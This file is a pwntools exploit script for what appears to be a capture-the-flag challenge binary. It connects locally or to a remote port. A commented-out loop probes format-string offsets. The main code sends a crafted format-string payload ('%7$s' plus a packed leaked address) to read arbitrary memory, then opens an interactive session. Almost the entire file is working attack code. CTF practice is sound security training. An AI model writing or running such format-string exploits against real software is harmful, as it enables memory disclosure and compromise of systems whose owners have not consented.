#!/usr/bin/env python3

from pwn import *

exe = ELF("./chal_patched")

context.binary = exe


def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r)
    else:
        r = remote("addr", 1337)

    return r


def main():
    """
    for i in range(1, 15):
        r = conn()
        r.recvline()
        r.sendline(f"AAAAAAAA|%{i}$p".encode())
        print(i)
        print(r.recvline())
        r.close()
    """
    r = conn()
    offset = 6
    r.recvuntil(b': ')
    nam_addr = int(r.recvline(), 16)
    payload = b'AAAA' + f'%{offset + 1}$s'.encode() + p64(nam_addr)
    payload = f'%{offset + 1}$s'.encode() + b'\x00' * 4 + p64(nam_addr)
    #payload = p64(nam_addr) + b'%6$s\x00\x00\x00\x00'
    print(payload)
    r.sendline(payload)

    print(r.recvall())

    # good luck pwning :)
     



    r.interactive()


if __name__ == "__main__":
    main()
